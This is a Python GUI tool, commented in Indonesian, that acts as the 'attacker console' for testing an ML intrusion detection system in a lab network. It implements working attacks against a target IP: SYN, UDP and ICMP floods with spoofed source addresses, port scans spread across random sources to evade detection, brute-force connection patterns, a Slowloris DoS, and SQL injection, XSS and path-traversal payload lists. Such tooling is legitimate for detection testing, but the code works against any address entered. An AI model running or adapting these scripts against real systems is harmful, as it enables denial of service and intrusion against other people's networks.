#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SAGEDRAL-ML — ATTACKER CONSOLE (GUI)
====================================
Satu aplikasi lengkap (Tkinter, stdlib) untuk laptop ATTACKER (Windows) di
`ether2` MikroTik (VLAN attacker 192.168.88.0/24, gateway Linux 192.168.88.1).

Menjalankan SEMUA skenario serangan yang memang dirancang untuk diuji &
dideteksi oleh SAGEDRAL-ML, lengkap dengan "Harapan Deteksi" per skenario
(apa yang seharusnya muncul di dashboard / sagedral-ml.log) supaya sisi
defense dapat dicocokkan 1:1 dengan sisi attack.

Target default = VICTIM `192.168.20.50` (di `ether3`, VLAN victim). Semua paket
attacker->victim WAJIB melintasi sensor Linux (routing antar-VLAN di Linux) =>
diinspeksi. Lihat peskiza.md §2/§15/§16.

Skenario (ref peskiza.md §15/§16):
  S1  Traffic Normal (baseline)      -> NORMAL (tanpa alert)        [HTTP nyata]
  S2  Port Scan TERDISTRIBUSI        -> GAP F-010 (lolos, by design evasi) [spoof/probe]
  S2c Port Scan SATU SUMBER          -> PortScan HIGH -> BLOCK (SIG-002+BEH-001)
  S3  SYN Flood (banyak src palsu)   -> DDoS -> ALERT (SIG-001/BEH-005, spoof tak diblok)
  S3i ICMP Flood (satu sumber)       -> DDoS (SIG-003)
  S4  UDP Flood                      -> DDoS (BEH-005b per-dst; fix F-013)
  S5  Brute Force TERDISTRIBUSI      -> tertangkap DDoS via volume (F-014 PARTIAL)
  S5b Brute Force SATU SUMBER        -> BruteForce -> BLOCK (SIG-005/006+BEH-003)
  S6  DoS Slowloris                  -> DoS_Slowloris (ML)          [socket nyata]
  S7  Web Attack (SQLi/XSS/traversal)-> WebAttack (ML)              [HTTP nyata]

CATATAN KEAMANAN: skrip spoofed memakai IP sumber PALSU acak (host asli tak
pernah jadi sumber -> tak ikut terblokir). Skenario socket/HTTP nyata (S1/S6/S7)
memakai IP asli attacker (whitelist lab -> terdeteksi tanpa diblok).

Dependensi: Python 3.8+. Skenario spoofed (S2/S2c/S3/S3i/S4/S5/S5b) butuh
`scapy` + (Windows) Npcap <https://npcap.com/>. Skenario S1/S6/S7 hanya stdlib.
Jalankan sebagai Administrator (raw socket).
"""
from __future__ import annotations

import ipaddress
import os
import queue
import random
import socket
import sys
import threading
import time
import urllib.parse
import urllib.request

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext

APP_TITLE = "SAGEDRAL-ML — Attacker Console"
DEFAULT_TARGET = "192.168.20.50"

# ---------------------------------------------------------------------------
# Scapy dimuat malas (lazy) supaya GUI tetap terbuka walau scapy belum ada.
# ---------------------------------------------------------------------------
_SCAPY = {"ok": False, "err": None, "mod": None}


def _load_scapy():
    if _SCAPY["mod"] is not None or _SCAPY["err"] is not None:
        return _SCAPY["ok"]
    try:
        from scapy.all import IP, TCP, UDP, ICMP, Raw, send, conf  # noqa
        conf.verb = 0
        _SCAPY["mod"] = {"IP": IP, "TCP": TCP, "UDP": UDP, "ICMP": ICMP,
                         "Raw": Raw, "send": send, "conf": conf}
        _SCAPY["ok"] = True
    except Exception as exc:  # pragma: no cover - environment dependent
        _SCAPY["err"] = str(exc)
        _SCAPY["ok"] = False
    return _SCAPY["ok"]


def _is_admin() -> bool:
    try:
        if os.name == "nt":
            import ctypes
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        return os.geteuid() == 0
    except Exception:
        return False


TOP_100_PORTS = [
    7, 9, 13, 21, 22, 23, 25, 26, 37, 53, 79, 80, 81, 88, 106, 110, 111, 113,
    119, 135, 139, 143, 144, 179, 199, 389, 427, 443, 444, 445, 465, 513, 514,
    515, 543, 544, 548, 554, 587, 631, 646, 873, 990, 993, 995, 1025, 1026,
    1027, 1028, 1029, 1110, 1433, 1434, 1720, 1723, 1755, 1900, 2000, 2001,
    2049, 2121, 2717, 3000, 3128, 3306, 3389, 3986, 4899, 5000, 5009, 5051,
    5060, 5101, 5190, 5357, 5432, 5631, 5666, 5800, 5900, 6000, 6001, 6646,
    7070, 8000, 8008, 8009, 8080, 8081, 8443, 8888, 9100, 9999, 10000, 32768,
    49152, 49153, 49154, 49155, 49156, 49157,
]

SQLI = [
    "' OR '1'='1", "' OR 1=1--", "'; DROP TABLE users;--", "' UNION SELECT NULL,NULL--",
    "admin'--", "1' AND SLEEP(5)--", "' OR 'x'='x", "1;SELECT * FROM information_schema.tables",
]
XSS = [
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "\"><svg/onload=alert(1)>",
    "javascript:alert(document.cookie)", "<body onload=alert('xss')>",
]
TRAVERSAL = [
    "../../../../etc/passwd", "..\\..\\..\\windows\\win.ini",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd", "/../../../../boot.ini",
]
WEB_PARAMS = ["id", "q", "search", "user", "page", "file", "cat", "name"]
WEB_PATHS = ["/", "/index.php", "/login", "/admin", "/search", "/product", "/api/user"]


def _rand_spoofed_src() -> str:
    """IPv4 publik-terlihat acak; hindari RFC1918/loopback/multicast agar tidak
    bentrok dengan IP asli attacker (192.168.88.x)."""
    while True:
        a = random.randint(1, 223)
        if a in (10, 127, 169, 192):
            continue
        b = random.randint(0, 255)
        if a == 172 and 16 <= b <= 31:
            continue
        if a == 192 and b == 168:
            continue
        return f"{a}.{b}.{random.randint(0, 255)}.{random.randint(1, 254)}"


# ---------------------------------------------------------------------------
# Katalog skenario — satu sumber kebenaran untuk UI + harapan deteksi.
# field "needs_scapy": butuh scapy+Npcap. "params": kolom yang ditampilkan.
# ---------------------------------------------------------------------------
SCENARIOS = {
    "S1": {
        "name": "S1 · Traffic Normal (baseline)",
        "needs_scapy": False,
        "expect": "NORMAL — skor < 0.5, TIDAK ada alert. Membuktikan 0 false-positive "
                  "pada trafik sah (ref F-009). Kalau muncul alert di sini = FP, catat.",
        "params": {"count": ("Jumlah request HTTP", "20"),
                   "interval": ("Jeda antar-request (detik)", "1.0"),
                   "port": ("Port web victim", "80")},
    },
    "S2": {
        "name": "S2 · Port Scan TERDISTRIBUSI (src acak/probe)",
        "needs_scapy": True,
        "expect": "GAP TERDOKUMENTASI (F-010): TIDAK terdeteksi. Tiap probe pakai IP sumber "
                  "berbeda -> korelasi per-source BEH-001 tak terpicu. Ini uji evasi; "
                  "harapan = blocklist TETAP kosong. Untuk deteksi positif pakai S2c.",
        "params": {"ports": ("Ports (top100 / 1-1000 / 22,80,443)", "top100"),
                   "interval": ("Jeda antar-probe (detik)", "0.02")},
    },
    "S2c": {
        "name": "S2c · Port Scan SATU SUMBER (deteksi PortScan)",
        "needs_scapy": True,
        "expect": "PortScan HIGH -> action BLOCKED (SIG-002 + BEH-001). IP sumber (palsu tetap) "
                  "masuk nftables blocklist. Membuktikan deteksi+blocking scan terkonsentrasi "
                  "(ref F-011 ✅).",
        "params": {"src_ip": ("IP sumber palsu TETAP (jangan IP asli)", "203.0.113.77"),
                   "ports": ("Ports (top100 / 1-100)", "top100"),
                   "interval": ("Jeda antar-probe (detik)", "0.03")},
    },
    "S3": {
        "name": "S3 · SYN Flood (banyak sumber palsu)",
        "needs_scapy": True,
        "expect": "DDoS HIGH -> action ALERTED (SIG-001 + BEH-005 korelasi per-tujuan). "
                  "Sengaja TIDAK memblok: sumber palsu/acak (source_reliable=False) => "
                  "blokir IP palsu percuma. Ref F-012 ✅ (desain benar).",
        "params": {"port": ("Port target", "80"),
                   "pps": ("Paket/detik", "500"),
                   "duration": ("Durasi (detik)", "20"),
                   "src_count": ("Jumlah IP palsu unik", "1000")},
    },
    "S3i": {
        "name": "S3i · ICMP Flood (satu sumber)",
        "needs_scapy": True,
        "expect": "DDoS HIGH (SIG-003: proto ICMP, fwd_pkts>=50, pps tinggi dalam satu flow). "
                  "Pakai satu sumber agar paket masuk ke SATU flow (ICMP dst_port=0).",
        "params": {"src_ip": ("IP sumber palsu TETAP", "198.51.100.23"),
                   "pps": ("Paket/detik", "300"),
                   "duration": ("Durasi (detik)", "15")},
    },
    "S4": {
        "name": "S4 · UDP Flood",
        "needs_scapy": True,
        "expect": "DDoS (BEH-005b korelasi volume semua-protokol per-tujuan, perbaikan F-013). "
                  "Verifikasi live ulang: harusnya kini ALERTED (sebelumnya lolos).",
        "params": {"port": ("Port UDP target", "53"),
                   "pps": ("Paket/detik", "600"),
                   "duration": ("Durasi (detik)", "15"),
                   "payload": ("Ukuran payload (byte)", "64")},
    },
    "S5": {
        "name": "S5 · Brute Force TERDISTRIBUSI (src acak)",
        "needs_scapy": True,
        "expect": "PARTIAL (F-014): klasifikasi BruteForce MELESET (BEH-003 per-source tak "
                  "terpicu karena src acak), TAPI volume -> tertangkap sebagai DDoS (ALERTED). "
                  "Untuk klasifikasi BruteForce yang benar pakai S5b.",
        "params": {"ports": ("Port auth (22,3389,8080)", "22,3389,8080"),
                   "attempts": ("Percobaan per-port", "200"),
                   "duration": ("Durasi maks (detik)", "20")},
    },
    "S5b": {
        "name": "S5b · Brute Force SATU SUMBER (deteksi BruteForce)",
        "needs_scapy": True,
        "expect": "BruteForce -> action BLOCKED (SIG-005 SSH / SIG-006 RDP + BEH-003 korelasi "
                  ">=15 flow ke port auth dari satu sumber). IP sumber palsu tetap masuk blocklist.",
        "params": {"src_ip": ("IP sumber palsu TETAP", "203.0.113.90"),
                   "ports": ("Port auth (22,3389)", "22,3389"),
                   "attempts": ("Percobaan per-port", "60"),
                   "duration": ("Durasi maks (detik)", "20")},
    },
    "S6": {
        "name": "S6 · DoS Slowloris (socket nyata)",
        "needs_scapy": False,
        "expect": "DoS_Slowloris (ML). Banyak koneksi half-open, header dicicil, tak pernah "
                  "selesai. Butuh VICTIM threaded (victim_gui.py). Catatan F-017: flow slow-held "
                  "mungkin jarang di-emit live -> deteksi bisa lemah; amati sagedral-ml.log.",
        "params": {"port": ("Port web victim", "80"),
                   "connections": ("Jumlah koneksi", "200"),
                   "duration": ("Durasi jaga koneksi (detik)", "40"),
                   "interval": ("Jeda trickle header (detik)", "10")},
    },
    "S7": {
        "name": "S7 · Web Attack (SQLi/XSS/traversal, HTTP nyata)",
        "needs_scapy": False,
        "expect": "WebAttack (ML). Request HTTP nyata berisi payload SQLi/XSS/path-traversal "
                  "ke victim. Tidak meng-exploit apa pun (victim = server statis lab).",
        "params": {"port": ("Port web victim", "80"),
                   "requests": ("Jumlah request", "300"),
                   "interval": ("Jeda antar-request (detik)", "0.05")},
    },
}

SCENARIO_ORDER = ["S1", "S2", "S2c", "S3", "S3i", "S4", "S5", "S5b", "S6", "S7"]


def _parse_ports(spec: str):
    spec = (spec or "").strip().lower()
    if spec == "top100":
        return TOP_100_PORTS
    out = []
    for part in spec.split(","):
        part = part.strip()
        if not part:
            continue
        if "-" in part:
            lo, hi = part.split("-", 1)
            out.extend(range(int(lo), int(hi) + 1))
        else:
            out.append(int(part))
    return sorted(set(out))


# ---------------------------------------------------------------------------
# Implementasi serangan. Semua menerima (ctx) dengan: target, params, log(), stop()
# ---------------------------------------------------------------------------
class StopSignal(Exception):
    pass


class RunCtx:
    def __init__(self, target, params, log_fn, stop_event):
        self.target = target
        self.params = params
        self._log = log_fn
        self._stop = stop_event

    def log(self, msg=""):
        self._log(msg)

    def check_stop(self):
        if self._stop.is_set():
            raise StopSignal()

    def sleep(self, seconds):
        # tidur yang responsif terhadap Stop
        end = time.time() + max(0.0, seconds)
        while time.time() < end:
            self.check_stop()
            time.sleep(max(0.0, min(0.05, end - time.time())))


def run_normal(ctx: RunCtx):
    n = int(ctx.params["count"])
    interval = float(ctx.params["interval"])
    port = int(ctx.params["port"])
    url = f"http://{ctx.target}:{port}/"
    ctx.log(f"[S1] {n}x HTTP GET -> {url} (IP asli attacker, harus NORMAL)")
    ok = 0
    for i in range(n):
        ctx.check_stop()
        try:
            with urllib.request.urlopen(url, timeout=4) as r:
                r.read(256)
                ok += 1
        except Exception as exc:
            ctx.log(f"  [!] request {i + 1} gagal: {exc}")
        if (i + 1) % 5 == 0:
            ctx.log(f"  [+] {ok}/{i + 1} sukses")
        ctx.sleep(interval)
    ctx.log(f"[DONE] {ok}/{n} GET sukses. Harapan: 0 alert (NORMAL).")


def _scapy():
    if not _load_scapy():
        raise RuntimeError(
            "scapy/Npcap tidak tersedia: " + str(_SCAPY["err"]) +
            "\n  pip install scapy  (+ Npcap: https://npcap.com/)")
    return _SCAPY["mod"]


def run_portscan(ctx: RunCtx, single_src=False):
    s = _scapy()
    IP, TCP, send = s["IP"], s["TCP"], s["send"]
    ports = _parse_ports(ctx.params["ports"])
    interval = float(ctx.params["interval"])
    fixed_src = ctx.params.get("src_ip") if single_src else None
    ctx.log("=" * 64)
    ctx.log(f"PORT SCAN -> {ctx.target} | {len(ports)} port | jeda {interval}s")
    ctx.log(f"SUMBER: {'TETAP ' + fixed_src if fixed_src else 'ACAK per-probe (evasi)'}")
    ctx.log("=" * 64)
    sent = 0
    for port in ports:
        ctx.check_stop()
        src = fixed_src or _rand_spoofed_src()
        pkt = IP(src=src, dst=ctx.target) / TCP(
            sport=random.randint(1024, 65535), dport=port, flags="S",
            seq=random.randint(1000, 0xFFFFFFFF), window=65535)
        send(pkt, verbose=0)
        sent += 1
        if sent % 20 == 0:
            ctx.log(f"  [+] {sent}/{len(ports)} probe | dport={port} src={src}")
        ctx.sleep(interval)
    ctx.log(f"[DONE] {sent} SYN probe terkirim.")


def run_syn_flood(ctx: RunCtx):
    s = _scapy()
    IP, TCP, send = s["IP"], s["TCP"], s["send"]
    port = int(ctx.params["port"])
    pps = int(ctx.params["pps"])
    duration = int(ctx.params["duration"])
    src_count = int(ctx.params["src_count"])
    pool = [_rand_spoofed_src() for _ in range(src_count)]
    ctx.log("=" * 64)
    ctx.log(f"SYN FLOOD -> {ctx.target}:{port} | ~{pps} pps | {duration}s | {src_count} src palsu")
    ctx.log("=" * 64)
    interval = 1.0 / max(pps, 1)
    end = time.time() + duration
    sent = 0
    last = time.time()
    while time.time() < end:
        ctx.check_stop()
        src = random.choice(pool)
        pkt = IP(src=src, dst=ctx.target) / TCP(
            sport=random.randint(1024, 65535), dport=port, flags="S",
            seq=random.randint(1000, 0xFFFFFFFF), window=65535)
        send(pkt, verbose=0)
        sent += 1
        if time.time() - last >= 2.0:
            ctx.log(f"  [+] {sent} SYN terkirim | src~{src}")
            last = time.time()
        time.sleep(interval)
    ctx.log(f"[DONE] {sent} SYN terkirim (DDoS).")


def run_icmp_flood(ctx: RunCtx):
    s = _scapy()
    IP, ICMP, send = s["IP"], s["ICMP"], s["send"]
    src = ctx.params["src_ip"]
    pps = int(ctx.params["pps"])
    duration = int(ctx.params["duration"])
    ctx.log("=" * 64)
    ctx.log(f"ICMP FLOOD -> {ctx.target} | src TETAP {src} | ~{pps} pps | {duration}s")
    ctx.log("=" * 64)
    interval = 1.0 / max(pps, 1)
    end = time.time() + duration
    sent = 0
    last = time.time()
    while time.time() < end:
        ctx.check_stop()
        pkt = IP(src=src, dst=ctx.target) / ICMP()
        send(pkt, verbose=0)
        sent += 1
        if time.time() - last >= 2.0:
            ctx.log(f"  [+] {sent} echo-request terkirim")
            last = time.time()
        time.sleep(interval)
    ctx.log(f"[DONE] {sent} ICMP terkirim (SIG-003).")


def run_udp_flood(ctx: RunCtx):
    s = _scapy()
    IP, UDP, Raw, send = s["IP"], s["UDP"], s["Raw"], s["send"]
    port = int(ctx.params["port"])
    pps = int(ctx.params["pps"])
    duration = int(ctx.params["duration"])
    plen = int(ctx.params["payload"])
    pool = [_rand_spoofed_src() for _ in range(500)]
    ctx.log("=" * 64)
    ctx.log(f"UDP FLOOD -> {ctx.target}:{port}/udp | ~{pps} pps | {duration}s | payload {plen}B")
    ctx.log("=" * 64)
    interval = 1.0 / max(pps, 1)
    end = time.time() + duration
    sent = 0
    last = time.time()
    while time.time() < end:
        ctx.check_stop()
        src = random.choice(pool)
        payload = bytes(random.getrandbits(8) for _ in range(plen))
        pkt = IP(src=src, dst=ctx.target) / UDP(
            sport=random.randint(1024, 65535), dport=port) / Raw(load=payload)
        send(pkt, verbose=0)
        sent += 1
        if time.time() - last >= 2.0:
            ctx.log(f"  [+] {sent} UDP terkirim | src~{src}")
            last = time.time()
        time.sleep(interval)
    ctx.log(f"[DONE] {sent} UDP terkirim.")


def run_brute_force(ctx: RunCtx, single_src=False):
    s = _scapy()
    IP, TCP, send = s["IP"], s["TCP"], s["send"]
    ports = _parse_ports(ctx.params["ports"])
    attempts = int(ctx.params["attempts"])
    duration = int(ctx.params["duration"])
    fixed_src = ctx.params.get("src_ip") if single_src else None
    ctx.log("=" * 64)
    ctx.log(f"BRUTE FORCE (signature) -> {ctx.target}:{ports} | {attempts}/port | maks {duration}s")
    ctx.log(f"SUMBER: {'TETAP ' + fixed_src if fixed_src else 'ACAK per-percobaan'}")
    ctx.log("[!] Hanya SIGNATURE jaringan brute force; tidak ada tebak-password.")
    ctx.log("=" * 64)
    end = time.time() + duration
    sent = 0
    last = time.time()
    for port in ports:
        for _ in range(attempts):
            ctx.check_stop()
            if time.time() >= end:
                break
            src = fixed_src or _rand_spoofed_src()
            sport = random.randint(1024, 65535)
            seq0 = random.randint(1000, 0xFFFFFFFF)
            send(IP(src=src, dst=ctx.target) / TCP(sport=sport, dport=port,
                 flags="S", seq=seq0, window=65535), verbose=0)
            send(IP(src=src, dst=ctx.target) / TCP(sport=sport, dport=port,
                 flags="R", seq=seq0 + 1, window=0), verbose=0)
            sent += 2
            if time.time() - last >= 2.0:
                ctx.log(f"  [+] port {port}: ~{sent} paket | src={src}")
                last = time.time()
            time.sleep(random.uniform(0.005, 0.03))
        if time.time() >= end:
            break
    ctx.log(f"[DONE] {sent} paket (signature brute force).")


def run_slowloris(ctx: RunCtx):
    port = int(ctx.params["port"])
    connections = int(ctx.params["connections"])
    duration = int(ctx.params["duration"])
    interval = float(ctx.params["interval"])
    ctx.log("=" * 64)
    ctx.log(f"SLOWLORIS -> {ctx.target}:{port} | {connections} koneksi | {duration}s (IP asli)")
    ctx.log("=" * 64)
    socks = []
    for i in range(connections):
        ctx.check_stop()
        try:
            sk = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sk.settimeout(4)
            sk.connect((ctx.target, port))
            sk.send(f"GET /?{random.randint(0, 99999)} HTTP/1.1\r\n".encode())
            sk.send(f"Host: {ctx.target}\r\n".encode())
            sk.send(b"User-Agent: Mozilla/5.0 (slowloris-lab)\r\n")
            socks.append(sk)
        except OSError:
            pass
        if (i + 1) % 50 == 0:
            ctx.log(f"  [+] {len(socks)} koneksi terbuka")
    ctx.log(f"[+] {len(socks)} koneksi half-open; menjaga hidup {duration}s...")
    end = time.time() + duration
    try:
        while time.time() < end and socks:
            ctx.check_stop()
            alive = []
            for sk in socks:
                try:
                    sk.send(f"X-a{random.randint(0, 9999)}: {random.randint(0, 9999)}\r\n".encode())
                    alive.append(sk)
                except OSError:
                    pass
            socks = alive
            ctx.log(f"  [~] {len(socks)} koneksi masih hidup")
            ctx.sleep(interval)
    finally:
        for sk in socks:
            try:
                sk.close()
            except OSError:
                pass
    ctx.log("[DONE] Slowloris selesai (harapan: DoS_Slowloris).")


def run_webattack(ctx: RunCtx):
    port = int(ctx.params["port"])
    n = int(ctx.params["requests"])
    interval = float(ctx.params["interval"])
    ctx.log("=" * 64)
    ctx.log(f"WEB ATTACK -> {ctx.target}:{port} | {n} request SQLi/XSS/traversal (IP asli)")
    ctx.log("=" * 64)
    pool = SQLI + XSS + TRAVERSAL
    sent = 0
    for i in range(n):
        ctx.check_stop()
        payload = random.choice(pool)
        uri = f"{random.choice(WEB_PATHS)}?{random.choice(WEB_PARAMS)}=" + urllib.parse.quote(payload)
        try:
            sk = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sk.settimeout(3)
            sk.connect((ctx.target, port))
            req = (f"GET {uri} HTTP/1.1\r\nHost: {ctx.target}\r\n"
                   f"User-Agent: sqlmap/1.0 (web-attack-lab)\r\n"
                   f"Referer: {uri}\r\nConnection: close\r\n\r\n")
            sk.send(req.encode())
            sk.recv(256)
            sk.close()
            sent += 1
        except OSError:
            pass
        if (i + 1) % 50 == 0:
            ctx.log(f"  [+] {sent}/{n} request terkirim")
        ctx.sleep(interval)
    ctx.log(f"[DONE] {sent} request web-attack (harapan: WebAttack).")


RUNNERS = {
    "S1": run_normal,
    "S2": lambda c: run_portscan(c, single_src=False),
    "S2c": lambda c: run_portscan(c, single_src=True),
    "S3": run_syn_flood,
    "S3i": run_icmp_flood,
    "S4": run_udp_flood,
    "S5": lambda c: run_brute_force(c, single_src=False),
    "S5b": lambda c: run_brute_force(c, single_src=True),
    "S6": run_slowloris,
    "S7": run_webattack,
}


# ---------------------------------------------------------------------------
# GUI
# ---------------------------------------------------------------------------
class AttackerGUI(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title(APP_TITLE)
        self.geometry("1020x680")
        self.minsize(900, 600)

        self._log_q: "queue.Queue[str]" = queue.Queue()
        self._stop_event = threading.Event()
        self._worker: threading.Thread | None = None
        self._param_vars: dict[str, tk.StringVar] = {}
        self._current = "S1"

        self._build_style()
        self._build_header()
        self._build_body()
        self._select_scenario("S1")
        self._poll_log()
        self._refresh_preflight()

    # ---- styling ----
    def _build_style(self):
        self.configure(bg="#0f1420")
        style = ttk.Style(self)
        try:
            style.theme_use("clam")
        except tk.TclError:
            pass
        style.configure("TFrame", background="#0f1420")
        style.configure("Card.TFrame", background="#161c2c")
        style.configure("TLabel", background="#0f1420", foreground="#c9d4e3")
        style.configure("Card.TLabel", background="#161c2c", foreground="#c9d4e3")
        style.configure("H.TLabel", background="#0f1420", foreground="#e8eef7",
                        font=("Segoe UI", 15, "bold"))
        style.configure("Sub.TLabel", background="#0f1420", foreground="#7f8ca3",
                        font=("Segoe UI", 9))
        style.configure("TButton", font=("Segoe UI", 10))
        style.configure("Go.TButton", font=("Segoe UI", 11, "bold"))

    # ---- header ----
    def _build_header(self):
        top = ttk.Frame(self)
        top.pack(fill="x", padx=14, pady=(12, 6))
        ttk.Label(top, text="⚔  SAGEDRAL-ML · Attacker Console", style="H.TLabel").pack(side="left")
        self.preflight_lbl = ttk.Label(top, text="", style="Sub.TLabel")
        self.preflight_lbl.pack(side="right")

        bar = ttk.Frame(self)
        bar.pack(fill="x", padx=14, pady=(0, 8))
        ttk.Label(bar, text="Target (victim):").pack(side="left")
        self.target_var = tk.StringVar(value=DEFAULT_TARGET)
        ttk.Entry(bar, textvariable=self.target_var, width=18).pack(side="left", padx=(6, 16))
        ttk.Button(bar, text="Ping target", command=self._ping_target).pack(side="left")
        ttk.Button(bar, text="Cek Npcap/scapy", command=self._check_scapy).pack(side="left", padx=6)

    # ---- body: left scenarios + params, right log ----
    def _build_body(self):
        body = ttk.Frame(self)
        body.pack(fill="both", expand=True, padx=14, pady=6)

        left = ttk.Frame(body, style="Card.TFrame")
        left.pack(side="left", fill="y", padx=(0, 10))

        ttk.Label(left, text="Skenario Serangan", style="Card.TLabel",
                  font=("Segoe UI", 11, "bold")).pack(anchor="w", padx=12, pady=(10, 4))
        self.scn_var = tk.StringVar(value="S1")
        box = ttk.Frame(left, style="Card.TFrame")
        box.pack(fill="x", padx=8)
        for key in SCENARIO_ORDER:
            rb = ttk.Radiobutton(box, text=SCENARIOS[key]["name"], value=key,
                                 variable=self.scn_var,
                                 command=lambda k=key: self._select_scenario(k))
            rb.pack(anchor="w", pady=1)

        ttk.Separator(left).pack(fill="x", padx=10, pady=8)
        ttk.Label(left, text="Parameter", style="Card.TLabel",
                  font=("Segoe UI", 11, "bold")).pack(anchor="w", padx=12)
        self.param_frame = ttk.Frame(left, style="Card.TFrame")
        self.param_frame.pack(fill="x", padx=12, pady=6)

        btns = ttk.Frame(left, style="Card.TFrame")
        btns.pack(fill="x", padx=12, pady=(6, 12))
        self.run_btn = ttk.Button(btns, text="▶  JALANKAN", style="Go.TButton",
                                  command=self._start)
        self.run_btn.pack(side="left")
        self.stop_btn = ttk.Button(btns, text="■ Stop", command=self._stop, state="disabled")
        self.stop_btn.pack(side="left", padx=8)

        # right column
        right = ttk.Frame(body)
        right.pack(side="left", fill="both", expand=True)

        exp = ttk.Frame(right, style="Card.TFrame")
        exp.pack(fill="x", pady=(0, 8))
        ttk.Label(exp, text="🛡  Harapan Deteksi (sisi defense)", style="Card.TLabel",
                  font=("Segoe UI", 10, "bold")).pack(anchor="w", padx=12, pady=(8, 2))
        self.expect_lbl = tk.Message(exp, width=560, text="", bg="#161c2c",
                                     fg="#8fd19e", font=("Segoe UI", 9))
        self.expect_lbl.pack(anchor="w", padx=12, pady=(0, 10), fill="x")

        logwrap = ttk.Frame(right, style="Card.TFrame")
        logwrap.pack(fill="both", expand=True)
        head = ttk.Frame(logwrap, style="Card.TFrame")
        head.pack(fill="x")
        ttk.Label(head, text="Log Serangan", style="Card.TLabel",
                  font=("Segoe UI", 10, "bold")).pack(side="left", padx=12, pady=6)
        ttk.Button(head, text="Bersihkan", command=self._clear_log).pack(side="right", padx=10)
        self.status_var = tk.StringVar(value="idle")
        ttk.Label(head, textvariable=self.status_var, style="Card.TLabel").pack(side="right")

        self.log = scrolledtext.ScrolledText(
            logwrap, bg="#0b0f17", fg="#d6e2f0", insertbackground="#d6e2f0",
            font=("Consolas", 9), relief="flat", wrap="word")
        self.log.pack(fill="both", expand=True, padx=8, pady=(0, 8))
        self._append("Siap. Pilih skenario, atur parameter, lalu JALANKAN.\n"
                     "Target default = victim 192.168.20.50. Jalankan sebagai Administrator.\n")

    # ---- scenario selection ----
    def _select_scenario(self, key):
        self._current = key
        self.scn_var.set(key)
        self.expect_lbl.config(text=SCENARIOS[key]["expect"])
        for w in self.param_frame.winfo_children():
            w.destroy()
        self._param_vars = {}
        for pkey, (label, default) in SCENARIOS[key]["params"].items():
            row = ttk.Frame(self.param_frame, style="Card.TFrame")
            row.pack(fill="x", pady=2)
            ttk.Label(row, text=label + ":", style="Card.TLabel",
                      width=28, anchor="w").pack(side="left")
            var = tk.StringVar(value=default)
            ttk.Entry(row, textvariable=var, width=16).pack(side="left")
            self._param_vars[pkey] = var

    # ---- preflight / checks ----
    def _refresh_preflight(self):
        admin = "ADMIN ✔" if _is_admin() else "BUKAN admin ✖ (raw socket gagal)"
        scapy = "scapy ✔" if _load_scapy() else "scapy/Npcap ✖"
        self.preflight_lbl.config(text=f"{admin}   ·   {scapy}")

    def _check_scapy(self):
        if _load_scapy():
            messagebox.showinfo("scapy", "scapy + backend siap untuk skenario spoofed.")
        else:
            messagebox.showwarning(
                "scapy belum siap",
                "Skenario spoofed (S2..S5b) butuh scapy + Npcap.\n\n"
                "  pip install scapy\n  Npcap: https://npcap.com/ (mode WinPcap compatible)\n\n"
                f"Detail: {_SCAPY['err']}")
        self._refresh_preflight()

    def _ping_target(self):
        tgt = self.target_var.get().strip()
        self._append(f"\n$ ping {tgt}\n")

        def worker():
            import subprocess
            cmd = (["ping", "-n", "3", tgt] if os.name == "nt"
                   else ["ping", "-c", "3", tgt])
            try:
                out = subprocess.run(cmd, capture_output=True, text=True, timeout=12)
                self._log_q.put(out.stdout + (out.stderr or ""))
            except Exception as exc:
                self._log_q.put(f"[!] ping gagal: {exc}\n")
        threading.Thread(target=worker, daemon=True).start()

    # ---- run / stop ----
    def _start(self):
        if self._worker and self._worker.is_alive():
            return
        key = self._current
        target = self.target_var.get().strip()
        try:
            ipaddress.ip_address(target)
        except ValueError:
            messagebox.showerror("Target salah", f"'{target}' bukan IP valid.")
            return
        if SCENARIOS[key]["needs_scapy"] and not _load_scapy():
            messagebox.showerror("scapy perlu",
                                 "Skenario ini butuh scapy + Npcap. Lihat 'Cek Npcap/scapy'.")
            return
        if SCENARIOS[key]["needs_scapy"] and not _is_admin():
            if not messagebox.askyesno(
                    "Bukan Administrator",
                    "Raw socket biasanya butuh hak Administrator. Tetap lanjut?"):
                return
        params = {k: v.get().strip() for k, v in self._param_vars.items()}
        self._stop_event.clear()
        ctx = RunCtx(target, params, lambda m: self._log_q.put(m + "\n"), self._stop_event)
        runner = RUNNERS[key]

        def worker():
            self._set_running(True, key)
            start = time.time()
            try:
                runner(ctx)
            except StopSignal:
                self._log_q.put("\n[!] DIHENTIKAN oleh user.\n")
            except Exception as exc:
                self._log_q.put(f"\n[FATAL] {type(exc).__name__}: {exc}\n")
            finally:
                self._log_q.put(f"[i] Selesai dalam {time.time() - start:.1f}s. "
                                "Verifikasi: dashboard Alerts / sagedral-ml.log / "
                                "nft list set inet sagedral blocklist\n")
                self._set_running(False, key)
        self._worker = threading.Thread(target=worker, daemon=True)
        self._worker.start()

    def _stop(self):
        self._stop_event.set()
        self.status_var.set("menghentikan…")

    def _set_running(self, running, key):
        def apply():
            self.run_btn.config(state="disabled" if running else "normal")
            self.stop_btn.config(state="normal" if running else "disabled")
            self.status_var.set(f"BERJALAN · {key}" if running else "idle")
        self.after(0, apply)

    # ---- log plumbing ----
    def _append(self, text):
        self.log.insert("end", text)
        self.log.see("end")

    def _clear_log(self):
        self.log.delete("1.0", "end")

    def _poll_log(self):
        try:
            while True:
                self._append(self._log_q.get_nowait())
        except queue.Empty:
            pass
        self.after(80, self._poll_log)


def main():
    if sys.platform == "win32":
        try:
            sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass
    app = AttackerGUI()
    app.mainloop()


if __name__ == "__main__":
    main()
